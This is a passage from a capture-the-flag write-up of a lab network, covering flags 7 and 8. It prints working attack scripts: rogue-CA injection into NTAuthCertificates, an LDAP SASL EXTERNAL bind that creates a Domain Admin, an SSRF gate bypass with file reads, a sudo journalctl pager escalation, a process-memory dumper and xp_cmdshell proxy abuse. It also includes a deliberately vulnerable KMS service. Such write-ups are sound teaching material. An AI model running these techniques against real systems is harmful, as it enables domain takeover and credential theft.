  $e.Properties['cACertificate'].Value = $arr
  $e.CommitChanges()
  'NTAUTH-WRITTEN count=' + $arr.Count | Out-File -Append $out -Encoding utf8
} catch { 'NTAUTH-FAIL ' + $_.Exception.Message | Out-File -Append $out -Encoding utf8 }
'END' | Out-File -Append $out -Encoding utf8
```

The exact result we observed on the certificates was:

```text
CA   12951862CE8F9157BA393273A582C181806E815F  CN=SQ10 Root CA
LEAF CDCB2BBB401762DB295A20B642451BDBF5D4E59E  CN=Administrator (issuer CN=SQ10 Root CA)
```

The `NTAuthCertificates` object in `ransommit.summit` then contained three CAs:

```text
COUNT 3
SUBJ CN=Summit Bridge CA THUMB CBF221981197A5CEED995E14A2D7C0BD6EAA7D3A ISSUER CN=Summit Bridge CA
SUBJ CN=SQ10 Root CA THUMB 12951862CE8F9157BA393273A582C181806E815F ISSUER CN=SQ10 Root CA
SUBJ CN=Ransommit-Summit-RootCA, DC=ransommit, DC=summit THUMB 4CF592977A0BB85C86BF0F108DD102EBA112ACB7 ISSUER CN=Ransommit-Summit-RootCA, DC=ransommit, DC=summit
```

Our earlier attempt to use a forged client certificate for PKINIT to the KDC was rejected with `KDC_ERR_CLIENT_NOT_TRUSTED (62)`. That route was a dead end here. The CA trust did, however, work for LDAP client-certificate authentication.

We exported the leaf certificate and its private key from `DC-CYPHER`'s `Cert:\LocalMachine\My` store:

```powershell
$out='C:\Windows\Temp\exportpfx.out'
'START' | Out-File $out -Encoding utf8
try {
  $cert = Get-ChildItem Cert:\LocalMachine\My | Where-Object { $_.Subject -eq 'CN=Administrator' -and $_.Issuer -like '*SQ10 Root CA*' } | Select-Object -First 1
  'cert=' + $cert.Thumbprint | Out-File -Append $out -Encoding utf8
  $pwd = ConvertTo-SecureString -String 'ExP0rt7!' -AsPlainText -Force
  Export-PfxCertificate -Cert $cert -FilePath 'C:\Windows\Temp\sq10export.pfx' -Password $pwd | Out-Null
  'EXPORTED size=' + (Get-Item 'C:\Windows\Temp\sq10export.pfx').Length | Out-File -Append $out -Encoding utf8
} catch { 'ERR ' + $_.Exception.Message | Out-File -Append $out -Encoding utf8 }
'END' | Out-File -Append $out -Encoding utf8
```

We copied `sq10export.pfx` back to our machine and split it into the leaf certificate chain and the private key:

```bash
openssl pkcs12 -in sq10export.pfx -passin pass:ExP0rt7! -clcerts -nokeys -out sq10-chain.crt
openssl pkcs12 -in sq10export.pfx -passin pass:ExP0rt7! -nocerts -nodes -out sq10.key
chmod 600 sq10.key
```

### 7.4 LDAP SASL EXTERNAL over StartTLS

Active Directory does not accept `SASL EXTERNAL` over LDAPS (port 636) in this configuration; an LDAPS EXTERNAL bind returns LDAP result code 7 (`authMethodNotSupported`). Per MS-ADTS, client-certificate SASL EXTERNAL is valid after a StartTLS upgrade on port 389.

We built a small raw-BER Python script that:

1. connects to `SUMMIT-DC:389` through the relay (`127.0.0.1:1389`),
2. sends the LDAP StartTLS extended request (`OID 1.3.6.1.4.1.1466.20037`),
3. upgrades the socket with `ssl.wrap_socket` using our client certificate and key (`CN=Administrator`, issued by the trusted `SQ10 Root CA`),
4. sends a raw `SASL EXTERNAL` bind (`BindRequest` with mechanism `EXTERNAL`),
5. after a successful bind, adds `CN=svc-flag7,CN=Users,DC=ransommit,DC=summit` with a known password and adds it to `Domain Admins`,
6. searches the new user to verify `memberOf`.

The script:

```python
import ssl, socket, sys, time

HOST='127.0.0.1'; PORT=1389
CERT='/tmp/sq10/sq10-chain.crt'; KEY='/tmp/sq10/sq10.key'
USER_DN='CN=svc-flag7,CN=Users,DC=ransommit,DC=summit'
USER_SAM='svc-flag7'
PWD='Fl4gS3ven!2026'
GROUP_DN='CN=Domain Admins,CN=Users,DC=ransommit,DC=summit'

def L(n):
    if n<128: return bytes([n])
    b=n.to_bytes((n.bit_length()+7)//8,'big')
    return bytes([0x80|len(b)])+b
def T(tag, content): return bytes([tag])+L(len(content))+content
def I(n):
    if n==0: b=b'\x00'
    else:
        bl=(n.bit_length()+8)//8
        b=n.to_bytes(bl,'big')
    return T(0x02,b)
def S(x): return T(0x04, x if isinstance(x,bytes) else x.encode())
def SET(items): return T(0x31, b''.join(items))
def SEQ(items): return T(0x30, b''.join(items))
def msg(mid, op): return T(0x30, I(mid)+op)

def recv_exact(sock,n):
    d=b''
    while len(d)<n:
        c=sock.recv(n-len(d))
        if not c: raise EOFError('closed')
        d+=c
    return d
def recv_msg(sock):
    hdr=recv_exact(sock,2)
    tag=hdr[0]; l=hdr[1]
    if l&0x80:
        k=l&0x7f; l=int.from_bytes(recv_exact(sock,k),'big')
    body=recv_exact(sock,l)
    return tag,body
def parse_tlv(d, i=0):
    tag=d[i]; i+=1
    l=d[i]; i+=1
    if l&0x80:
        k=l&0x7f; l=int.from_bytes(d[i:i+k],'big'); i+=k
    return tag, d[i:i+l], i+l
def parse_msg(body):
    tag, midv, i = parse_tlv(body, 0)
    mid=int.from_bytes(midv,'big')
    optag, opval, i = parse_tlv(body, i)
    return mid, optag, opval
def parse_result(opval):
    tag, rc, i = parse_tlv(opval, 0)
    rc=int.from_bytes(rc,'big')
    tag, mdn, i = parse_tlv(opval, i)
    tag, diag, i = parse_tlv(opval, i)
    return rc, mdn.decode('utf-8','replace'), diag.decode('utf-8','replace')
def send_op(sock, mid, optag, opval):
    sock.sendall(msg(mid, T(optag, opval)))

def main():
    s=socket.create_connection((HOST,PORT),timeout=15)
    st=bytes.fromhex('301d02010177188016312e332e362e312e342e312e313436362e3230303337')
    s.sendall(st)
    tag,body=recv_msg(s)
    mid, ot, ov = parse_msg(body)
    print('STARTTLS tag=%02x rc=%d' % (ot, parse_result(ov)[0]))
    ctx=ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    ctx.load_cert_chain(CERT,KEY)
    ss=ctx.wrap_socket(s,server_hostname='SUMMIT-DC.ransommit.summit')
    # bind
    send_op(ss,1,0x60, I(3)+S('')+T(0xa3,S('EXTERNAL')))
    tag,body=recv_msg(ss)
    mid,ot,ov=parse_msg(body); rc,mdn,diag=parse_result(ov)
    print('BIND rc=%d %s' % (rc,diag))
    if rc!=0: return
    # add user
    pwd=('"'+PWD+'"').encode('utf-16-le')
    def attr(n,vals): return SEQ([S(n), SET([S(v) for v in vals])])
    attrs=SEQ([
        attr('objectClass',['top','person','organizationalPerson','user']),
        attr('cn',['svc-flag7']),
        attr('sn',['Seven']),
        attr('givenName',['Flag']),
        attr('displayName',['Flag Seven']),
        attr('sAMAccountName',['svc-flag7']),
        attr('userPrincipalName',['svc-flag7@ransommit.summit']),
        attr('userAccountControl',['512']),
        attr('unicodePwd',[pwd]),
    ])
    addval=S(USER_DN)+attrs
    send_op(ss,2,0x68,addval)
    tag,body=recv_msg(ss)
    mid,ot,ov=parse_msg(body); rc,mdn,diag=parse_result(ov)
    print('ADD rc=%d mdn=%s diag=%s' % (rc,mdn,diag))
    # if user exists, reset password via modify
    if rc==68:
        modval=S(USER_DN)+SEQ([SEQ([T(0x0a,b'\x00'), SEQ([S('unicodePwd'), SET([S(pwd)])])])])
        send_op(ss,3,0x66,modval)
        tag,body=recv_msg(ss); mid,ot,ov=parse_msg(body); rc,mdn,diag=parse_result(ov)
        print('PWD-MOD rc=%d diag=%s' % (rc,diag))
    # add to Domain Admins
    change=SEQ([T(0x0a,b'\x00'), SEQ([S('member'), SET([S(USER_DN)])])])
    modval=S(GROUP_DN)+SEQ([change])
    send_op(ss,4,0x66,modval)
    tag,body=recv_msg(ss); mid,ot,ov=parse_msg(body); rc,mdn,diag=parse_result(ov)
    print('GROUP-ADD rc=%d diag=%s' % (rc,diag))
    # verify: search user memberOf and sAMAccountName
    filt=T(0x87,b'objectClass')
    sr=S(USER_DN)+T(0x0a,b'\x00')+T(0x0a,b'\x00')+I(0)+I(0)+T(0x01,b'\x00')+filt+SEQ([S('sAMAccountName'),S('memberOf')])
    send_op(ss,5,0x63,sr)
    while True:
        tag,body=recv_msg(ss); mid,ot,ov=parse_msg(body)
        if ot==0x64:
            print('SEARCH-ENTRY', ov[:300].hex())
        elif ot==0x65:
            print('SEARCH-DONE', parse_result(ov)[:2]); break
    ss.close()

main()
```

We first tested the StartTLS bind locally on `DC-CYPHER` (so the cert was in its machine store) and got:

```text
START
TLS mutual=True
BIND n=22 hex=3084000000100201016184000000070A010004000400
END
```

That 22-byte BindResponse is LDAP result code 0 (success). From our machine through the `127.0.0.1:1389` tunnel, the complete script produced:

```text
STARTTLS tag=78 rc=0
BIND rc=0
ADD rc=0 mdn= diag=
GROUP-ADD rc=0 diag=
SEARCH-ENTRY 3084000000...  (sAMAccountName=svc-flag7, memberOf=CN=Domain Admins,CN=Users,DC=ransommit,DC=summit)
SEARCH-DONE (0, '')
```

We had created `ransommit.summit\svc-flag7` with password `Fl4gS3ven!2026` and added it to `Domain Admins`.

### 7.5 Reading Files from `SUMMIT-DC`

With a Domain Admin account in `ransommit.summit`, we used a `psexec.py` command shell on `DC-CYPHER` (running as SYSTEM) and mapped `\\192.168.140.40\C$` as `svc-flag7`. The file-copy script:

```powershell
$out='C:\Windows\Temp\grab7.out'
'START' | Out-File $out -Encoding utf8
cmd /c "net use \\192.168.140.40\C$ /user:ransommit\svc-flag7 Fl4gS3ven!2026" 2>&1 | Out-File -Append $out -Encoding utf8
cmd /c "copy /y \\192.168.140.40\C$\Users\Administrator\Desktop\flag.txt C:\Windows\Temp\flag7-summit-dc.txt" 2>&1 | Out-File -Append $out -Encoding utf8
cmd /c "copy /y \\192.168.140.40\C$\Users\Administrator\Desktop\memo-from-the-managing-partner.txt C:\Windows\Temp\memo7-summit-dc.txt" 2>&1 | Out-File -Append $out -Encoding utf8
'END' | Out-File -Append $out -Encoding utf8
```

Output:

```text
START
The command completed successfully.

        1 file(s) copied.
        1 file(s) copied.
END
```

We downloaded both files and read them:

```bash
cat flag7-summit-dc.txt
cat memo7-summit-dc.txt
```

```text
THM{adcffs_r0gue_c4_summ1t_ecfa01a7}
To the Five --

Patience took the mountain. Five years of good suits and warm handshakes in that
draughty little diner, and they handed us their whole creek one trustee at a time.

The key is ours now, and I made certain it stays ours. I split it the way Adi
taught -- five shares, not copies, and no fewer than three of you can ever put it
whole again. Not four short of a quorum, not two clever ones alone in a room.
Three. That way no single traitor among you can sell it back, and no single hero
can take it back.

And I did not hide the pieces in some child's cipher. They live in the same field
every block of a real cipher lives and dies in -- two hundred and fifty-six of
them, and one irreducible way through. Know the field or the pieces are just noise.

Yield Everything. Trust Implicitly. (You know which four words those are.)

-- A. I. Tibet, Managing Partner
```

The memo gives the scheme for the final vault: 3-of-5 Shamir secret sharing over GF(256), with the AES irreducible polynomial `0x11b`. We also noticed the four words “Yield Everything. Trust Implicitly.” spell **YETI**, the room's recurring mascot; the custodians are the five “Frosty Five” characters shown later in the vault UI.

**Flag 7:** `THM{adcffs_r0gue_c4_summ1t_ecfa01a7}` — found in `C:\Users\Administrator\Desktop\flag.txt` on `SUMMIT-DC` (`192.168.140.40`), read via SMB as the newly created `ransommit\svc-flag7` Domain Admin account obtained through LDAP client-certificate SASL EXTERNAL.
---

## Flag 8 — The Vault Door (`summit-wallet`)

The final checkpoint ties together the whole summit range. The memo from `SUMMIT-DC` told us the master key was split into five shares with a 3-of-5 Shamir scheme over GF(256) using the AES polynomial `0x11b`, and that the real shares were on `.41`, `.42`, and `.43`. The wallet itself is on `.46:8080`.

We proceeded in host order: `SUMMIT-DC` (`.40`) → `summit-vault` (`.41`) → `summit-sign` (`.42`) → `summit-sql` (`.43`), then reconstructed the key and unlocked the vault.

### 8.1 Full port enumeration from `SUMMIT-DC` (`.40`)

We ran a full 1–65535 TCP connect scan from `SUMMIT-DC` (`192.168.140.40`) against `.41`, `.42`, and `.43`. Because `SUMMIT-DC` is Windows and did not have nmap installed, we used a PowerShell/C# threaded scanner executed via a `psexec` service:

```powershell
$out='C:\Users\Public\sq10full.out'
function W($m){ $m | Out-File $out -Append -Encoding ascii }
'START ' + (Get-Date -Format o) | Out-File $out -Encoding ascii
$code = @'
using System;
using System.Collections.Concurrent;
using System.Collections.Generic;
using System.Linq;
using System.Net.Sockets;
using System.Threading;
public class PSQ10Scan2 {
  public static List<int> Scan(string host, int timeoutMs, int workers) {
    var open = new ConcurrentBag<int>();
    int counter = 0;
    var threads = new List<Thread>();
    for (int w = 0; w < workers; w++) {
      var t = new Thread(() => {
        while (true) {
          int p = Interlocked.Increment(ref counter);
          if (p > 65535) break;
          try {
            using (var c = new TcpClient()) {
              var ar = c.BeginConnect(host, p, null, null);
              if (ar.AsyncWaitHandle.WaitOne(timeoutMs) && c.Connected) open.Add(p);
            }
          } catch {}
        }
      });
      t.IsBackground = true;
      t.Start();
      threads.Add(t);
    }
    foreach (var t in threads) t.Join();
    return open.OrderBy(x => x).ToList();
  }
}
'@
try { Add-Type -TypeDefinition $code -ErrorAction Stop } catch { W ('ADDTYPE ERR ' + $_.Exception.Message) }
foreach($h in @('192.168.140.41','192.168.140.42','192.168.140.43')){
  W ('SCAN ' + $h + ' ' + (Get-Date -Format o))
  try {
    $ports = [PSQ10Scan2]::Scan($h, 200, 1200)
    W ($h + ' OPEN: ' + ($ports -join ','))
  } catch { W ('ERR ' + $h + ' ' + $_.Exception.Message) }
}
W ('DONE ' + (Get-Date -Format o))
```

We uploaded it to `SUMMIT-DC` over SMB (`C$` as `RANSOMMIT\svc-flag7`) and launched it through `psexec.py`.

Result:

```text
START 2026-12-22T04:32:05.8067991+00:00
SCAN 192.168.140.41 2026-12-22T04:32:05.9786735+00:00
192.168.140.41 OPEN: 22,8080
SCAN 192.168.140.42 2026-12-22T04:32:18.1227308+00:00
192.168.140.42 OPEN: 22
SCAN 192.168.140.43 2026-12-22T04:32:30.1419807+00:00
192.168.140.43 OPEN: 1433
DONE 2026-12-22T04:32:42.2184332+00:00
```

So:

* `.41` exposes SSH 22 and the KMS HTTP API on 8080.
* `.42` exposes SSH 22 (the signing daemon on 7707 is reachable only through the Squid path).
* `.43` exposes Microsoft SQL Server on 1433.

### 8.2 Share 1 — `summit-vault` (`.41`)

The Squid proxy on `192.168.140.250:8080` is the only way to reach `.41:8080` from our machine. The KMS root response describes its API:

```bash
curl -s -x http://192.168.140.250:8080 http://192.168.140.41:8080/
```

```json
{
  "service": "Keystone KMS",
  "version": "1.5",
  "endpoints": [
    "/kms/v1/secrets",
    "/kms/v1/secrets/<name>",
    "/kms/v1/custody/mirror?target=<url>",
    "/healthz"
  ],
  "custody": "sealed custody keys are not served here; they live on the internal custody node http://127.0.0.1:9900/custody/v1/shard/<id> - use the mirror to reach it"
}
```

`/kms/v1/secrets` lists the public secrets:

```bash
curl -s -x http://192.168.140.250:8080 http://192.168.140.41:8080/kms/v1/secrets
```

```json
{
  "secrets": [
    "backup-s3-access",
    "backup-shard-cold",
    "db-replica-dsn",
    "grafana-admin-token",
    "keystone-master-key",
    "legacy-signing-kek",
    "shard-vault-02",
    "shard-vault-03",
    "signd-maint-credentials",
    "tls-web-frontend",
    "wallet-custody-shard"
  ],
  "note": "sealed custody keys are not listed"
}
```

The KMS source, readable through the mirror SSRF, documents the intended bug:

```python
#!/usr/bin/env python3
"""
summit-vault -- "Keystone" KMS / key-custody service  (AoC2026 Summit, shard 1)

Public API on :8080 serves ops secrets + a custody "mirror" fetch. The sealed
custody shard (shard-vault-01) is held ONLY by the internal custody node bound to
127.0.0.1:9900, reachable from outside only via the mirror (an SSRF). The internal
node keeps the original authorization flaw: the gate checks the RAW, case-sensitive
last path segment, but the backend URL-decodes + case-folds before lookup, so a
percent-encoded / case-changed id slips the gate yet resolves to the sealed shard.
Runs as the dedicated non-root user 'vaultsvc'.
"""
import json, os, sys, signal, threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import unquote, urlparse, parse_qs
import urllib.request

CONF = "/etc/keystone/secrets.json"
PUBLIC_BIND = ("0.0.0.0", 8080)
INTERNAL_BIND = ("127.0.0.1", 9900)
PROTECTED_RAW = "shard-vault-01"

def load_store():
    with open(CONF) as f:
        raw = json.load(f)
    return {k.lower(): v for k, v in raw.items()}

FULL = load_store()
PUBLIC_STORE = {k: v for k, v in FULL.items() if k != PROTECTED_RAW}   # sealed shard NOT public
INTERNAL_STORE = {PROTECTED_RAW: FULL[PROTECTED_RAW]}                  # only on the internal node
...
class InternalHandler(BaseHTTPRequestHandler):
    server_version = "Keystone-Custody/1.0"
    def do_GET(self):
        p = self.path.split("?", 1)[0]
        if p == "/healthz":
            return _json(self, 200, {"status": "ok", "node": "custody"})
        if p.startswith("/custody/v1/shard/"):
            raw = p[len("/custody/v1/shard/"):]
            if raw == PROTECTED_RAW:                       # raw, case-sensitive gate
                return _json(self, 403, {"error": "forbidden",
                                         "detail": "custody key '%s' is sealed" % raw})
            name = unquote(raw).lower()                    # decode + case-fold backend
            if name in INTERNAL_STORE:
                return _json(self, 200, {"name": name, "value": INTERNAL_STORE[name]})
            return _json(self, 404, {"error": "not_found", "name": name})
```

The public mirror endpoint fetches an arbitrary URL with `urllib.request.urlopen`, so it can reach the internal custody service on `127.0.0.1:9900`. The raw id is blocked:

```bash
curl -s -x http://192.168.140.250:8080 -G \
  'http://192.168.140.41:8080/kms/v1/custody/mirror' \
  --data-urlencode 'target=http://127.0.0.1:9900/custody/v1/shard/shard-vault-01'
```

```json
{
  "error": "mirror_failed",
  "detail": "HTTP Error 403: Forbidden"
}
```

Percent-encoding the `1` as `%31` slips past the raw gate and is normalized by the backend:

```bash
curl -s -x http://192.168.140.250:8080 -G \
  'http://192.168.140.41:8080/kms/v1/custody/mirror' \
  --data-urlencode 'target=http://127.0.0.1:9900/custody/v1/shard/shard-vault-0%31'
```

```json
{
  "name": "shard-vault-01",
  "value": "96fd009afb553136bee7def26728fa09"
}
```

We also read the full KMS configuration file through the file-read side of the SSRF (`target=file:///etc/keystone/secrets.json`):

```json
{
  "tls-web-frontend": "d1f4c0a9b7e34562a0ff11c2de980a71",
  "grafana-admin-token": "glsa_7Fk2pQ9xRm4Tn1Vb8Zc",
  "backup-s3-access": "AKIA5SUMMITDEMO0000:wJalrXutnFEMI/EXAMPLEKEY",
  "db-replica-dsn": "postgres://ro:ch4ng3m3@summit-sql.ransommit.summit:5432/ledger",
  "shard-vault-01": "96fd009afb553136bee7def26728fa09",
  "legacy-signing-kek": "a7c9e2f10b84d6358e71a4c0ff23198d",
  "signd-maint-credentials": "signer.lane:K3yst0ne-S1gner-L4ne#2026",
  "shard-vault-02": "717da15c584837047ccf62e5e2479feb",
  "shard-vault-03": "74b646e42ed80d9f5fd780b72c31b28e",
  "keystone-master-key": "2f97b89693011ccec5f72f9cb1538acc",
  "wallet-custody-shard": "5af4eed773f2b77f639cd5c586a8a1db",
  "backup-shard-cold": "3455cce80cf9e6e2d4a21cdc21755654"
}
```

Only `shard-vault-01` is the real share from the vault host; the other `shard-vault-*` / `backup-shard-cold` / `wallet-custody-shard` entries are decoys/distractors and do not interpolate to the wallet key. The `signd-maint-credentials` secret is the credential for the next host:

```bash
curl -s -x http://192.168.140.250:8080 \
  http://192.168.140.41:8080/kms/v1/secrets/signd-maint-credentials
```

```json
{
  "name": "signd-maint-credentials",
  "value": "signer.lane:K3yst0ne-S1gner-L4ne#2026"
}
```

So:

```text
Share 1 (.41): 96fd009afb553136bee7def26728fa09
```

### 8.3 Share 2 — `summit-sign` (`.42`)

We now had a username and password for `.42`:

```text
signer.lane : K3yst0ne-S1gner-L4ne#2026
```

Password authentication is enabled on `.42`'s SSHD (unlike the other summit hosts). From `SUMMIT-DC` we connected with PuTTY's `plink.exe` using the host key fingerprint `SHA256:KIPgLrQXWAsvULYGeCSa4QrEXvtrMQSthf5rM/sTNf0`:

```bat
C:\Windows\Temp\plink.exe -batch -ssh -hostkey "SHA256:KIPgLrQXWAsvULYGeCSa4QrEXvtrMQSthf5rM/sTNf0" ^
  -pw "K3yst0ne-S1gner-L4ne#2026" signer.lane@192.168.140.42 "id; hostname"
```

```text
uid=1001(signer.lane) gid=1002(signer.lane) groups=1002(signer.lane),1001(signops)
summit-sign
```

`sudo -l` gave:

```text
Matching Defaults entries for signer.lane on summit-sign:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User signer.lane may run the following commands on summit-sign:
    (root) SETENV: NOPASSWD: /usr/bin/journalctl -u signd*, /usr/bin/journalctl -u signd* -n *, /bin/systemctl restart signd.service, /bin/systemctl status signd.service
```

The service files are readable. The signing daemon source at `/opt/signd/signd.py` explains where shard 2 lives and how to extract it:

```python
#!/usr/bin/env python3
"""
summit-sign  --  "Ledger" transfer-signing daemon  (AoC2026 Summit, shard 2)

At rest the shard lives ONLY as ciphertext (/etc/signd/shard.enc) wrapped by a
root-only key. A root ExecStartPre (unseal.py) decrypts it into the service's
private tmpfs runtime dir (/run/signd/shard). This daemon loads that plaintext
into process memory and immediately UNLINKS the tmpfs copy -- so after startup the
plaintext shard exists ONLY in this process's memory, and nowhere on disk. The
design survives restarts/reboots because the ciphertext + root key persist.

Genuinely functional: answers HMAC-SHA256 signing requests over TCP 7707 using a
SEPARATE service key (never the shard).

INTENDED EXTRACTION (shard 2): privesc to root locally (sudo journalctl GTFOBins,
see /etc/sudoers.d/40-signops) -- or use the relaxed ptrace_scope -- then dump this
process's memory:   gcore $(pidof -x signd.py)   /   /proc/<pid>/mem
and grep the marker 'SUMMIT_SHARD2:' for the hex shard.
Runs as the dedicated non-root user 'signsvc'.
"""
import hmac, hashlib, os, signal, socket, sys, threading, time

RUNTIME_SHARD = "/run/signd/shard"   # tmpfs, placed by root unseal pre-start
BIND = ("0.0.0.0", 7707)
SERVICE_KEY = hashlib.sha256(b"ledger-signing-service-key-v2").digest()

def load_shard():
    with open(RUNTIME_SHARD, "r") as f:
        shard_hex = f.read().strip()
    blob = ("SUMMIT_SHARD2:" + shard_hex).encode()  # long-lived heap marker
    try:
        os.remove(RUNTIME_SHARD)   # drop the tmpfs plaintext -> memory-only
    except FileNotFoundError:
        pass
    return blob

SHARD_IN_MEM = load_shard()
...
```

And the unit file:

```ini
[Unit]
Description=Ledger transfer-signing daemon (Summit)
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
User=signsvc
Group=signsvc
RuntimeDirectory=signd
RuntimeDirectoryMode=0700
ExecStartPre=+/usr/bin/python3 /opt/signd/unseal.py
ExecStart=/usr/bin/python3 /opt/signd/signd.py
Restart=on-failure
RestartSec=2
LimitCORE=infinity

[Install]
WantedBy=multi-user.target
```

The process ran as `signsvc` (PID 598):

```text
signsvc      598  0.0  0.7 246448 15200 ?        Ssl  00:39   0:00 /usr/bin/python3 /opt/signd/signd.py
```

We could not read `/proc/598/maps` or use `gcore` as `signer.lane` because the process belongs to another UID and `/proc/sys/kernel/yama/ptrace_scope` is 0 but the classic UID check still applies. The intended route is the `sudo journalctl` GTFOBins escalation: `sudo` permits `journalctl -u signd*` with `SETENV`, and `journalctl` invokes a pager when its stdout is a TTY. Setting `SYSTEMD_PAGER` to a script we control, and setting `SYSTEMD_PAGERSECURE=0` so the pager is not forced into secure mode, executes our script as root. The script then opens `/proc/<pid>/mem` and searches every readable mapping for the `SUMMIT_SHARD2:` marker.

Our memory dumper (`pwn42.py`):

```python
#!/usr/bin/python3
import os,re,sys
out=open('/tmp/pwn.out','w')
out.write('uid=%s euid=%s\n'%(os.getuid(),os.geteuid()))
pid=None
for d in os.listdir('/proc'):
    if d.isdigit():
        try:
            cmd=open('/proc/%s/cmdline'%d,'rb').read().replace(b'\0',b' ').decode('latin1')
            if 'signd.py' in cmd:
                pid=int(d); out.write('pid=%d cmd=%s\n'%(pid,cmd)); break
        except Exception: pass
if not pid:
    out.write('no pid\n'); out.close(); sys.exit(0)
maps=[]
for line in open('/proc/%d/maps'%pid):
    parts=line.split()
    if len(parts)<2: continue
    rng,perms=parts[0],parts[1]
    if 'r' not in perms: continue
    a,b=rng.split('-'); a=int(a,16); b=int(b,16)
    if b-a > 64*1024*1024: continue
    maps.append((a,b,perms,line.strip()))
out.write('regions=%d\n'%len(maps))
found=set()
fd=os.open('/proc/%d/mem'%pid, os.O_RDONLY)
for a,b,perms,line in maps:
    try:
        os.lseek(fd,a,os.SEEK_SET)
        data=os.read(fd,b-a)
    except Exception as e:
        continue
    marker=b'SUMMIT_SHARD2:'
    idx=0
    while True:
        i=data.find(marker, idx)
        if i<0: break
        j=i+len(marker)
        m=re.match(rb'[0-9a-fA-F]+', data[j:j+128])
        if m:
            found.add(m.group(0).decode())
            out.write('FOUND %s in %s\n'%(m.group(0).decode(), line))
        idx=i+1
os.close(fd)
out.write('total=%d\n'%len(found))
with open('/tmp/shard2.txt','w') as f:
    for s in sorted(found): f.write(s+'\n')
out.close()
```

We uploaded it to `/home/signer.lane/pwn.py` and executed it through `script` (to give `journalctl` a TTY) as root:

```bash
script -q -c 'sudo -n SYSTEMD_PAGER=/home/signer.lane/pwn.py SYSTEMD_PAGERSECURE=0 /usr/bin/journalctl -u signd.service' /dev/null
```

The script wrote `/tmp/pwn.out` and `/tmp/shard2.txt` as root:

```text
-rw-r--r-- 1 root root 172 Dec 22 05:02 /tmp/pwn.out
-rw-r--r-- 1 root root  33 Dec 22 05:02 /tmp/shard2.txt
uid=0 euid=0
pid=598 cmd=/usr/bin/python3 /opt/signd/signd.py
regions=63
FOUND cd3a657c315cddec28ce6fa01179103a in 7ab98cc00000-7ab98ce00000 rw-p 00000000 00:00 0
total=1
```

We verified the failure modes as well: without `SYSTEMD_PAGERSECURE=0`, `journalctl` ran `less` in secure mode and `!` was disabled (`Command not available`); with `SYSTEMD_PAGERSECURE=0` our configured pager executed as root.

So:

```text
Share 2 (.42): cd3a657c315cddec28ce6fa01179103a
```

### 8.4 Share 3 — `summit-sql` (`.43`)

`.43` exposes only TCP 1433. From `SUMMIT-DC` (`192.168.140.40`) we connected over Windows integrated authentication using PowerShell's `System.Data.SqlClient.SqlConnection` with `Integrated Security=SSPI`. We ran these queries via a PowerShell script launched as `RANSOMMIT\svc-flag7` on `.40`.

The `ShardDB` database contains a single table, `dbo.KeyShards`:

```sql
SELECT ShardId, ShardName, CONVERT(varchar(max),Payload,2), Algo, Note
FROM ShardDB.dbo.KeyShards;
```

```text
1 | ledger-test | 00DC2359...100 | AES_256 | scratch/test shard - not production
2 | summit-sql-old | 00DC2359...6A72 | AES_256 | rotated 2026-08; superseded, retained for rollback
3 | summit-sql | 00DC2359...C0AD | AES_256 sym key (SummitShardKey); pwd = ledger KEK (escrow) | Shamir share 3/5. Sealed by sym key SummitShardKey (pwd=ledger KEK). KEK not on disk - held in the keyholder's custody escrow backup (admin/SYSTEM only). RESTORE it, read dbo.CustodyKEK, then OPEN SYMMETRIC KEY + DECRYPTBYKEY the payload.
4 | backup-copy | 00DC2359...11CDD | AES_256 | offsite backup copy - DO NOT USE for reconstruction
5 | staging | 00DC2359...FA87 | AES_256 | staging env scratch
```

(The payload column is large; the full hex was extracted and used only for ShardId 3.)

`C:\ProgramData\Summit\CUSTODY.txt` on `.43` gives the keyholder's identity:

```text
SUMMIT CAPITAL PARTNERS : custody node
 Desk:      Records & Archives
 Keyholder: Blizzard Bear
 "Small bear. Big ROAR. The ledger is mine."
 Property of the Frosty Five.
```

The SQL Server instance's backup history shows a database backup named `KeyEscrow`:

```sql
SELECT b.database_name, b.name, m.physical_device_name,
       CONVERT(varchar(30),b.backup_start_date), b.type
FROM msdb.dbo.backupset b
JOIN msdb.dbo.backupmediafamily m ON b.media_set_id=m.media_set_id
ORDER BY b.backup_start_date DESC;
```

```text
KeyEscrow |  | C:\Windows\Temp\keyescrow.bak | Nov  6 2026  5:07AM | D
```

The local Windows account `blizzard.bear` exists on `.43` (description “Records & Archives custody (Frosty Five)”). `xp_cmdshell` initially runs as the SQL service account `ransommit\svc_sqlsummit`, which only belongs to `BUILTIN\Users` and `Performance Monitor Users` and cannot read `C:\Users\blizzard.bear`. It does have `SeImpersonatePrivilege`. We noticed `sys.credentials` contained an `##xp_cmdshell_proxy_account##` credential bound to `RANSOMMIT\svc-flag7`. In SQL Server, when a non-sysadmin login executes `xp_cmdshell`, SQL Server uses that proxy credential. Using the sysadmin session we created a non-sysadmin SQL login `sq10lowx` in `master`, granted it `EXECUTE` on `master.dbo.xp_cmdshell`, and connected as it:

```powershell
$ErrorActionPreference='Continue'
$out='C:\Users\Public\low.out'
'START' | Out-File $out -Encoding utf8
try {
  $c=New-Object System.Data.SqlClient.SqlConnection("Server=192.168.140.43,1433;Database=master;Integrated Security=SSPI;TrustServerCertificate=True;Connect Timeout=8")
  $c.Open()
  $cmd=$c.CreateCommand()
  try { $cmd.CommandText="DROP LOGIN sq10lowx"; $null=$cmd.ExecuteNonQuery() } catch {}
  $cmd.CommandText="CREATE LOGIN sq10lowx WITH PASSWORD='L0wPr1v!2026', CHECK_POLICY=OFF, CHECK_EXPIRATION=OFF"
  $null=$cmd.ExecuteNonQuery()
  $cmd.CommandText="CREATE USER sq10lowx FOR LOGIN sq10lowx"
  $null=$cmd.ExecuteNonQuery()
  $cmd.CommandText="GRANT EXECUTE ON master.dbo.xp_cmdshell TO sq10lowx"
  $null=$cmd.ExecuteNonQuery()
  $c.Close()

  $c2=New-Object System.Data.SqlClient.SqlConnection("Server=192.168.140.43,1433;Database=master;User Id=sq10lowx;Password=L0wPr1v!2026;TrustServerCertificate=True;Connect Timeout=8")
  $c2.Open()
  $cmd2=$c2.CreateCommand()
  $cmd2.CommandText="SELECT SUSER_SNAME(), IS_SRVROLEMEMBER('sysadmin')"
